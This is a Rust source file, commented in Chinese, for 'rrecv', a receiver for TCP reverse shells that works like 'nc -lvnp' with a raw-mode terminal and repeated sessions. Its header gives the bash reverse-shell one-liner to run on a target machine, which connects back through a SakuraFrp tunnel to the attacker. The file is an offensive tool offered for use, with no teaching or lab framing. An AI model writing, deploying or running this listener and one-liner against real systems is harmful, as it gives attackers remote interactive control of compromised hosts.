// rrecv — 纯 TCP 反弹 Shell 接收端（Rust，零第三方依赖）
//
// 用法：
//   ./rrecv [端口]     默认 4444
//
// 配合手机上的 SakuraFrp：把本地这个端口映射到公网，
// 目标机执行 `bash -i >& /dev/tcp/<SakuraFrp公网地址>/<端口> 0>&1` 即可反弹回来。
//
// 特性：
//   - 原始终端（raw mode），像 nc -lvnp 一样交互
//   - 支持连续接受多个会话（上一个断开后自动回到监听）
//   - Ctrl-C 自动恢复终端并退出
use std::io::{self, Read, Write};
use std::net::{TcpListener, TcpStream};
use std::thread;

#[repr(C)]
#[derive(Clone, Copy)]
struct Termios {
    c_iflag: u32,
    c_oflag: u32,
    c_cflag: u32,
    c_lflag: u32,
    c_line: u8,
    c_cc: [u8; 32],
    c_ispeed: u32,
    c_ospeed: u32,
}

extern "C" {
    fn tcgetattr(fd: i32, t: *mut Termios) -> i32;
    fn tcsetattr(fd: i32, act: i32, t: *const Termios) -> i32;
    fn signal(sig: i32, handler: extern "C" fn(i32)) -> usize;
}

const TCSANOW: i32 = 0;
const ECHO: u32 = 0o0000010;
const ICANON: u32 = 0o0000002;
const IEXTEN: u32 = 0o0100000;
const VMIN: usize = 6;
const VTIME: usize = 5;

static mut OLD_T: Option<Termios> = None;

extern "C" fn on_signal(_sig: i32) {
    unsafe {
        if let Some(t) = OLD_T {
            tcsetattr(0, TCSANOW, &t);
        }
    }
    std::process::exit(130);
}

fn enable_raw() -> Option<Termios> {
    unsafe {
        let mut old: Termios = std::mem::zeroed();
        if tcgetattr(0, &mut old) != 0 {
            return None;
        }
        let mut raw = old;
        raw.c_lflag &= !(ECHO | ICANON | IEXTEN);
        raw.c_cc[VMIN] = 1;
        raw.c_cc[VTIME] = 0;
        if tcsetattr(0, TCSANOW, &raw) != 0 {
            return None;
        }
        OLD_T = Some(old);
        Some(old)
    }
}

fn restore(t: &Termios) {
    unsafe {
        tcsetattr(0, TCSANOW, t);
        OLD_T = None;
    }
}

fn session(mut stream: TcpStream, peer: String) {
    println!("[*] 会话建立: {}", peer);
    let old = enable_raw();

    let mut out = match stream.try_clone() {
        Ok(s) => s,
        Err(e) => {
            println!("[!] clone 失败: {}", e);
            if let Some(ref t) = old { restore(t); }
            return;
        }
    };

    // 子线程：socket -> stdout
    let reader = thread::spawn(move || {
        let mut buf = [0u8; 8192];
        let stdout = io::stdout();
        let mut so = stdout.lock();
        loop {
            match out.read(&mut buf) {
                Ok(0) | Err(_) => break,
                Ok(n) => {
                    if so.write_all(&buf[..n]).is_err() { break; }
                    let _ = so.flush();
                }
            }
        }
    });

    // 主线程：stdin -> socket
    let mut buf = [0u8; 4096];
    loop {
        match io::stdin().read(&mut buf) {
            Ok(0) | Err(_) => break,
            Ok(n) => {
                if stream.write_all(&buf[..n]).is_err() { break; }
                let _ = stream.flush();
            }
        }
    }

    if let Some(ref t) = old { restore(t); }
    let _ = reader.join();
    println!("\r\n[*] 会话关闭: {}，继续监听…", peer);
}

fn main() {
    unsafe {
        signal(1, on_signal); // SIGHUP
        signal(2, on_signal); // SIGINT
        signal(15, on_signal); // SIGTERM
    }

    let port: u16 = std::env::args()
        .nth(1)
        .and_then(|s| s.parse().ok())
        .unwrap_or(4444);

    match TcpListener::bind(("0.0.0.0", port)) {
        Ok(listener) => {
            println!("[*] rrecv 监听 0.0.0.0:{}", port);
            println!("[*] 用 SakuraFrp 把本地端口 {} 映射到公网，目标机反弹到该地址", port);
            println!("[*] Ctrl-C 退出并恢复终端");
            for conn in listener.incoming() {
                match conn {
                    Ok(s) => {
                        let peer = s.peer_addr()
                            .map(|a| a.to_string())
                            .unwrap_or_else(|_| "?".into());
                        session(s, peer);
                    }
                    Err(e) => println!("[!] accept 失败: {}", e),
                }
            }
        }
        Err(e) => {
            println!("[!] 绑定端口 {} 失败: {}", port, e);
            std::process::exit(1);
        }
    }
}
